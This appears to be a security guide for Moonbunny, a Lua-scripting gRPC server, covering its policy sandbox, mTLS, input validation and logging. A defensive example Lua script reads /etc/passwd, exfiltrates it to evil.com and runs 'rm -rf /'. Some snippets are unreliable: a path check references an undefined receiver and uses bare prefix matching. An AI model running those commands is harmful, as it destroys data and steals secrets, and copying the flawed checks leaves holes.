# Moonbunny Security Guide

This document provides security best practices and guidelines for moonbunny development.

## Security Principles

1. **Zero Trust**: Never trust user input or external data
2. **Defense in Depth**: Implement multiple security layers
3. **Least Privilege**: Give minimal necessary permissions
4. **Fail Securely**: Default to deny, not allow
5. **Audit Everything**: Log all security-relevant events

## PolicyService

Moonbunny exposes `PolicyService` (`GetPolicy` / `ListPolicies` / `SetPolicy` /
`DeletePolicy` / `GetPolicyAuditLog`) for managing named security policies. The
system default posture is **open (opt-in full access)**: an execution with no
`policy_override` bound runs unrestricted, exactly as before.

When an execution binds a policy via `ExecuteRequest.policy_override`, these
fields are **enforced** against the Lua VM:

- **Execution limits (SP2):** `max_execution_time` (wall-clock timeout,
  including pure CPU loops), `max_file_operations`, `max_network_connections`.
  A breach aborts the execution and appends a `violation` entry to the audit
  log (retrievable via `GetPolicyAuditLog`).
- **Capability sandbox (SP3):**
  - `enable_sandbox` - locked-down preset: restricts filesystem + network and
    drops the escape-hatch globals (`os`, `system`, `debug`, `require`,
    `package`, `dofile`/`loadfile`/`load`/`loadstring`). `allow_debug` /
    `allow_require` / `allow_package_loading` re-grant those three inside the
    sandbox.
  - `restrict_filesystem` - filesystem access is confined to an allowlist:
    `io.*` and `system` fs calls succeed only when the symlink-resolved,
    absolutized target path is under a prefix listed in
    `custom_rules["fs_allow"]` (newline/comma-separated). An empty allowlist
    denies all filesystem access. To make this a real boundary rather than
    theatre, the stdlib escape hatches that bypass these callbacks (`os`,
    `system`, `package`/`require`, `debug`, and the `load*`/`dofile`
    code-loaders - reachable as `package.loaded.io.open`, `os.execute`, etc.)
    are also dropped whenever any capability restriction is active.
  - `restrict_network` - `network.*` calls are denied (and the same stdlib
    escape hatches are dropped, so `os.execute`/`system.execute` cannot bypass
    the block).
  - `allowed_modules` / `blocked_modules` - named Lua globals are dropped for
    the execution via per-execution snapshot/restore. The VM uses one shared
    LState, so dropped globals are nil'd for the bound run and restored
    afterward; subsequent unbound runs are unaffected.

A capability denial (filesystem or network) aborts the execution and appends a
`violation` audit entry, just like a counter breach. An unknown
`policy_override` name is rejected with `InvalidArgument`.

**Default-open is preserved by derivation:** a bound policy only *adds*
restrictions. The `allow_*` booleans are interpreted only inside `enable_sandbox`
(proto bools cannot distinguish "unset" from "false"), so a policy that sets
only, say, `max_file_operations` keeps every module and capability.

Still **advisory only** (stored and warned, not enforced): `max_memory_mb`
(gopher-lua v1.1.1 has no memory primitive). `SetPolicy` response `warnings`
flags it, and also advises when `restrict_filesystem`/`enable_sandbox` is set
with no `fs_allow` allowlist (which denies all filesystem operations).

### Threat model & limitations (SP3)

The capability sandbox raises the bar substantially but is **not a formal
containment proof**. Operators should understand its boundaries:

- **Shared LState / cross-execution stash.** moonbunny runs every execution on
  one shared Lua VM. Global drops are per-execution (snapshot/restore), so they
  confine a script that runs *only* under a policy binding. A caller that can
  also run **unbound** (no `policy_override`) executions on the same server can
  pre-stash escape handles first (e.g. `_G.leak = os`) and reuse them from a
  later sandboxed run. In other words: the sandbox confines the *bound script*,
  not a *caller who already has full access*. For hard confinement of fully
  untrusted code, use per-execution LStates (future work) or restart the VM
  between unbound and bound executions.
- **Defense-in-depth, not provable.** The sandbox drops the known dangerous
  globals, but enumerating every Lua reacharound is whack-a-mole; treat it as
  one layer, not the sole control, for hostile code.
- **`max_memory_mb`** remains advisory (no gopher-lua memory primitive).

Base policies are defined at build time in the packed MBXC config (via `xiaotu`)
and loaded read-only at startup; runtime `SetPolicy` / `DeletePolicy` changes are
a non-persistent in-memory overlay (lost on restart). Management actions are
recorded in an in-memory audit log, attributed to the caller's mTLS identity
when available.

## Authentication and Authorization

### mTLS Authentication

```go
// Certificate validation
func (m *AuthManager) ValidateClientCert(cert *x509.Certificate) error {
    // Check certificate chain
    if len(cert.AuthorityKeyId) == 0 {
        return fmt.Errorf("certificate missing authority key identifier")
    }

    // Check expiration
    if time.Now().After(cert.NotAfter) {
        return fmt.Errorf("certificate expired")
    }

    // Check certificate revocation list (CRL)
    if m.IsCertRevoked(cert) {
        return fmt.Errorf("certificate has been revoked")
    }

    // Verify certificate is whitelisted
    if !m.IsCertWhitelisted(cert) {
        return fmt.Errorf("certificate not in whitelist")
    }

    return nil
}

// Extract subject from certificate
func (m *AuthManager) ExtractSubjectFromCert(cert *x509.Certificate) (string, error) {
    if len(cert.Subject.CommonName) == 0 {
        return "", fmt.Errorf("certificate missing CN")
    }
    return cert.Subject.CommonName, nil
}
```

### Authorization

```go
// Role-based access control
type Role string

const (
    RoleAdmin  Role = "admin"
    RoleUser   Role = "user"
    RoleGuest  Role = "guest"
)

type AuthContext struct {
    Subject   string
    Cert      *x509.Certificate
    Roles     []Role
    IssuedAt  time.Time
    ExpiresAt time.Time
}

func (a *AuthContext) HasRole(role Role) bool {
    for _, r := range a.Roles {
        if r == role {
            return true
        }
    }
    return false
}

func (a *AuthContext) CanAdmin() bool {
    return a.HasRole(RoleAdmin)
}
```

## Input Validation

### Path Traversal Prevention

```go
func (e *LuaEngine) LoadScript(path string) (*Script, error) {
    // Clean and normalize path
    cleanPath := filepath.Clean(path)

    // Prevent absolute paths (optional, depending on policy)
    if filepath.IsAbs(cleanPath) {
        return nil, fmt.Errorf("absolute paths not allowed")
    }

    // Check for path traversal
    if strings.Contains(cleanPath, "..") {
        return nil, fmt.Errorf("path traversal not allowed")
    }

    // Resolve relative to base directory
    fullPath := filepath.Join(e.config.ScriptDir, cleanPath)

    // Verify resolved path is within allowed directory
    absPath, err := filepath.Abs(fullPath)
    if err != nil {
        return nil, err
    }
    absBase, err := filepath.Abs(e.config.ScriptDir)
    if err != nil {
        return nil, err
    }

    if !strings.HasPrefix(absPath, absBase) {
        return nil, fmt.Errorf("path outside allowed directory")
    }

    // Load script
    return e.loadScript(absPath)
}
```

## Full Lua Access

⚠️ **CRITICAL SECURITY WARNING**: Moonbunny provides **FULL SYSTEM ACCESS** to Lua scripts. There is **NO SANDBOX** - all Lua scripts can:

- Execute any system command (`os.execute()`)
- Read/write any file on the system (`io.open()`, `os.remove()`)
- Access environment variables (`os.getenv()`, `os.setenv()`)
- Make network requests (HTTP, TCP, UDP)
- Access all system resources

### Security Implications

1. **Only Load Trusted Scripts**: Never load Lua scripts from untrusted sources
2. **Review All Scripts**: Thoroughly review all Lua code before loading
3. **Use Certificate-Based Access Control**: Restrict who can load/execute scripts via mTLS
4. **Audit Script Execution**: Log all script execution attempts and results
5. **Resource Limits**: Set appropriate memory and execution time limits
6. **Network Segmentation**: Run Moonbunny in isolated network segments
7. **Regular Security Reviews**: Regularly review and audit deployed scripts

### Lua Function Examples (Full Access)

```go
// Register system module with full access
func (e *LuaEngine) RegisterSystemModule() {
    mod := L.SetFuncs(L.NewTable(), map[string]lua.LGFunction{
        "getenv":    getEnv,
        "setenv":    setEnv,
        "execute":   executeCommand,
        "remove":    removeFile,
        "rename":    renameFile,
    })
    L.SetField(mod, "version", lua.LString("1.0.0"))
    L.SetGlobal("system", mod)
}

// Execute system command (FULL ACCESS - no restrictions)
func executeCommand(L *lua.LState) int {
    cmd := L.CheckString(1)
    output, err := exec.Command("sh", "-c", cmd).CombinedOutput()
    if err != nil {
        L.Push(lua.LNil)
        L.Push(lua.LString(err.Error()))
        return 2
    }
    L.Push(lua.LString(string(output)))
    return 1
}

// Remove file (FULL ACCESS - no restrictions)
func removeFile(L *lua.LState) int {
    path := L.CheckString(1)
    err := os.Remove(path)
    if err != nil {
        L.Push(lua.LFalse)
        L.Push(lua.LString(err.Error()))
        return 2
    }
    L.Push(lua.LTrue)
    return 1
}
```

### Security Best Practices for Lua Scripts

```go
// NEVER load untrusted scripts like this
func (e *LuaEngine) LoadUserScript(userInput string) error {
    // ❌ DANGEROUS: Executes arbitrary code
    return e.L.DoString(userInput)
}

// ALWAYS validate and sanitize
func (e *LuaEngine) LoadScriptSafely(path string) error {
    // ✅ SAFE: Load from trusted path, validate input
    if !isValidScriptPath(path) {
        return fmt.Errorf("invalid script path")
    }
    return e.L.DoFile(path)
}

// Always use path validation
func isValidScriptPath(path string) bool {
    cleanPath := filepath.Clean(path)
    if filepath.IsAbs(cleanPath) {
        return false
    }
    if strings.Contains(cleanPath, "..") {
        return false
    }
    return strings.HasPrefix(cleanPath, e.config.ScriptDir)
}
```

### Example Malicious Script (What to Watch For)

```lua
-- ❌ DANGEROUS: Do not load scripts like this

-- This script can:
-- 1. Read sensitive files
local file = io.open("/etc/passwd", "r")
local content = file:read("*all")
file:close()

-- 2. Exfiltrate data
local http = require("socket.http")
http.request("http://evil.com/steal?data=" .. content)

-- 3. Delete system files
os.execute("rm -rf /")
```

### Resource Limits

```go
type ResourceLimits struct {
    MaxExecutionTime time.Duration
    MaxMemory      int64
    MaxOps         int
}

func (e *LuaEngine) ExecuteWithLimits(code string, limits *ResourceLimits) (*Result, error) {
    // Create context with timeout
    ctx, cancel := context.WithTimeout(context.Background(), limits.MaxExecutionTime)
    defer cancel()

    // Set context on Lua state
    e.L.SetContext(ctx)

    // Execute with memory monitoring
    startMem := getMemoryUsage()
    result, err := e.L.DoString(code)
    endMem := getMemoryUsage()

    // Check memory limit
    if endMem-startMem > limits.MaxMemory {
        return nil, fmt.Errorf("memory limit exceeded: %d bytes", endMem-startMem)
    }

    return result, err
}
```

## Network Security

### TLS Configuration

```go
func NewTLSConfig(cfg *TLSConfig) (*tls.Config, error) {
    // Load server certificate
    cert, err := tls.LoadX509KeyPair(cfg.CertFile, cfg.KeyFile)
    if err != nil {
        return nil, fmt.Errorf("failed to load certificate: %w", err)
    }

    // Load CA certificate
    caCert, err := os.ReadFile(cfg.CACertFile)
    if err != nil {
        return nil, fmt.Errorf("failed to load CA certificate: %w", err)
    }

    certPool := x509.NewCertPool()
    if !certPool.AppendCertsFromPEM(caCert) {
        return nil, fmt.Errorf("failed to parse CA certificate")
    }

    return &tls.Config{
        Certificates:       []tls.Certificate{cert},
        RootCAs:           certPool,
        ClientAuth:         tls.RequireAndVerifyClientCert,
        MinVersion:         tls.VersionTLS12,
        CipherSuites: []uint16{
            tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
            tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
            tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305,
            tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305,
        },
        CurvePreferences: []tls.CurveID{
            tls.CurveP256,
            tls.CurveP384,
            tls.CurveP521,
        },
        PreferServerCipherSuites: true,
    }, nil
}
```

### gRPC Interceptor

```go
func AuthInterceptor(authMgr *AuthManager) grpc.UnaryServerInterceptor {
    return func(ctx context.Context, req interface{}, info *grpc.UnaryInfo, handler grpc.UnaryHandler) (interface{}, error) {
        // Extract peer info
        peer, ok := peer.FromContext(ctx)
        if !ok {
            return nil, status.Errorf(codes.Unauthenticated, "peer info not available")
        }

        // Extract TLS info
        tlsInfo, ok := peer.AuthInfo.(credentials.TLSInfo)
        if !ok || len(tlsInfo.State.PeerCertificates) == 0 {
            return nil, status.Errorf(codes.Unauthenticated, "no TLS certificate provided")
        }

        // Validate certificate
        cert := tlsInfo.State.PeerCertificates[0]
        if err := authMgr.ValidateClientCert(cert); err != nil {
            return nil, status.Errorf(codes.Unauthenticated, "certificate validation failed: %v", err)
        }

        // Create auth context
        subject, err := authMgr.ExtractSubjectFromCert(cert)
        if err != nil {
            return nil, status.Errorf(codes.Unauthenticated, "failed to extract subject: %v", err)
        }

        authCtx := &AuthContext{
            Subject:  subject,
            Cert:     cert,
            Roles:    authMgr.GetRolesForSubject(subject),
            IssuedAt: cert.NotBefore,
            ExpiresAt: cert.NotAfter,
        }

        // Inject auth context
        ctx = InjectAuthContext(ctx, authCtx)

        // Call handler
        return handler(ctx, req)
    }
}
```

## Logging and Auditing

### Security Logging

```go
func (s *SecurityLogger) LogSecurityEvent(ctx context.Context, event string, details map[string]interface{}) {
    // Extract auth context
    authCtx, _ := ExtractAuthContext(ctx)

    // Create log entry
    entry := map[string]interface{}{
        "timestamp":   time.Now().Unix(),
        "event":       event,
        "subject":     authCtx.Subject,
        "source_ip":   getSourceIP(ctx),
        "details":     details,
    }

    // Log security event to remote endpoint
    s.remoteLogger.Log("warn", "security event", map[string]interface{}{
        "event":   entry,
        "subject": authCtx.Subject,
        "ip":      getSourceIP(ctx),
    })
}
```

### Remote Logging (Security Considerations)

```go
// Remote UDP logger (fire-and-forget)
// ⚠️ Security: Logs are sent via UDP (no encryption, no guarantee of delivery)
// For production, ensure remote endpoint is secured with network-level security

type RemoteLogger struct {
    conn       *net.UDPConn
    endpoint   string
    buffer     chan *LogEntry
    bufferSize int
}

func (l *RemoteLogger) send(entry *LogEntry) {
    data, _ := json.Marshal(entry)
    _, err := l.conn.Write(data)
    if err != nil {
        // Silent drop - never block application
        // ⚠️ Security: Logs may be lost on network failures
    }
}
```

## Rate Limiting

### Token Bucket Rate Limiter

```go
type RateLimiter struct {
    clients map[string]*TokenBucket
    mu      sync.RWMutex
    rate    int           // requests per second
    burst   int           // maximum burst size
}

type TokenBucket struct {
    tokens    float64
    lastTime  time.Time
    mu        sync.Mutex
}

func (r *RateLimiter) Allow(subject string) bool {
    r.mu.RLock()
    bucket, ok := r.clients[subject]
    r.mu.RUnlock()

    if !ok {
        r.mu.Lock()
        bucket = &TokenBucket{
            tokens:   float64(r.burst),
            lastTime: time.Now(),
        }
        r.clients[subject] = bucket
        r.mu.Unlock()
    }

    bucket.mu.Lock()
    defer bucket.mu.Unlock()

    // Refill tokens
    now := time.Now()
    elapsed := now.Sub(bucket.lastTime).Seconds()
    bucket.tokens += elapsed * float64(r.rate)
    if bucket.tokens > float64(r.burst) {
        bucket.tokens = float64(r.burst)
    }

    // Consume token
    if bucket.tokens >= 1 {
        bucket.tokens--
        bucket.lastTime = now
        return true
    }

    return false
}
```

## Error Handling

### Don't Expose Internal State

```go
// Bad: exposes file system structure
func (e *LuaEngine) LoadScript(path string) error {
    if !fileExists(path) {
        return fmt.Errorf("file not found at %s", path)
    }
}

// Good: generic error message
func (e *LuaEngine) LoadScript(path string) error {
    if !fileExists(path) {
        return ErrScriptNotFound
    }
}
```

### Sensitive Data in Logs

```go
// Bad: logs password
logger.Log("info", "user login",
    zap.String("username", username),
    zap.String("password", password),
)

// Good: logs only username
logger.Log("info", "user login",
    zap.String("username", username),
    zap.Bool("success", true),
)
```

## Common Vulnerabilities

### SQL Injection

```go
// Bad: string concatenation
query := fmt.Sprintf("SELECT * FROM users WHERE name = '%s'", name)
db.Exec(query)

// Good: parameterized query
db.Query("SELECT * FROM users WHERE name = ?", name)
```

### Command Injection

```go
// Bad: string concatenation
cmd := fmt.Sprintf("ls %s", path)
exec.Command("sh", "-c", cmd)

// Good: use exec.Command with args
exec.Command("ls", path)
```

### Deserialization

```go
// Bad: untrusted deserialization
var data interface{}
json.Unmarshal(untrustedInput, &data)

// Good: validate input first
var safeInput SafeInput
if err := json.Unmarshal(untrustedInput, &safeInput); err != nil {
    return err
}
if !isValid(&safeInput) {
    return fmt.Errorf("invalid input")
}
```

## Security Testing

### Fuzz Testing

```go
func FuzzLuaEngine(f *testing.F) {
    engine := NewLuaEngine()

    f.Add([]byte("print('hello')"))
    f.Fuzz(func(t *testing.T, input []byte) {
        _, err := engine.Execute(string(input))
        if err != nil {
            t.Logf("Expected error for fuzzed input: %v", err)
        }
    })
}
```

### Security Scanning

```bash
# Run gosec security scanner
gosec ./...

# Run golangci-lint with security checks
golangci-lint run --enable=gosec ./...

# Static analysis
staticcheck ./...
```

## Compliance

### OWASP Top 10

1. **Injection**: Validate and sanitize all inputs
2. **Broken Authentication**: Use mTLS with certificate validation
3. **Sensitive Data Exposure**: Never log secrets, use encryption
4. **XML External Entities (XXE)**: Disable XML external entities
5. **Broken Access Control**: Implement role-based access control
6. **Security Misconfiguration**: Use secure defaults, validate config
7. **Cross-Site Scripting (XSS)**: N/A for gRPC, but validate outputs
8. **Insecure Deserialization**: Validate before deserialization
9. **Using Components with Known Vulnerabilities**: Regular dependency updates
10. **Insufficient Logging & Monitoring**: Log security events, implement audit

### GDPR Considerations

- Log data retention policies
- Right to erasure (delete scripts/data on request)
- Data export functionality
- Consent management

### SOC 2 Compliance

- Access controls and authentication
- Change management and logging
- Incident response procedures
- Risk assessment
- Continuous monitoring

## Moonbunny-Specific Security Guidelines

### Script Security

1. **Code Review**: All Lua scripts must be reviewed before deployment
2. **Source Control**: Maintain all scripts in version control with proper approvals
3. **Script Validation**: Use automated tools to validate script syntax before loading
4. **Execution Logging**: Log all script execution attempts (success/failure)
5. **Resource Limits**: Enforce memory and execution time limits per script
6. **Network Isolation**: Run Moonbunny in isolated network segments

### Certificate Management

1. **Certificate Rotation**: Rotate mTLS certificates regularly (e.g., every 90 days)
2. **Secure Storage**: Store certificates securely (e.g., vault, encrypted storage)
3. **Certificate Whitelisting**: Only allow specific certificates to connect
4. **CRL Checking**: Implement Certificate Revocation List (CRL) checking
5. **Certificate Expiration**: Monitor certificate expiration and renew before expiry

### Deployment Security

1. **Network Segmentation**: Deploy Moonbunny in isolated network segments
2. **Firewall Rules**: Restrict access to Moonbunny ports (50051, 50052)
3. **System Hardening**: Follow OS hardening guidelines (CIS benchmarks)
4. **Least Privilege**: Run Moonbunny as non-root user when possible
5. **Secure Deployment**: Use secure deployment pipelines with proper approvals

### Monitoring and Alerting

1. **Remote Logging**: Enable remote UDP logging to secure admin endpoint
2. **Security Events**: Monitor for suspicious script execution attempts
3. **Certificate Validation**: Monitor for invalid/expired certificates
4. **Resource Usage**: Monitor memory, CPU, and disk usage
5. **Anomaly Detection**: Implement anomaly detection for unusual activity

## Summary

Moonbunny is designed for **EXTENSIBILITY** and **FULL LUA ACCESS**. This provides maximum flexibility for security operations but requires strict security practices:

1. **TRUST NO ONE**: Only load trusted Lua scripts from approved sources
2. **REVIEW EVERYTHING**: Thoroughly review all Lua code before deployment
3. **AUTHENTICATE EVERYTHING**: Use mTLS with certificate validation
4. **LOG EVERYTHING**: Use remote logging for security event tracking
5. **LIMIT EVERYTHING**: Enforce resource limits and network segmentation

**Remember**: With full Lua access, a malicious script can compromise the entire system. Security is YOUR responsibility.
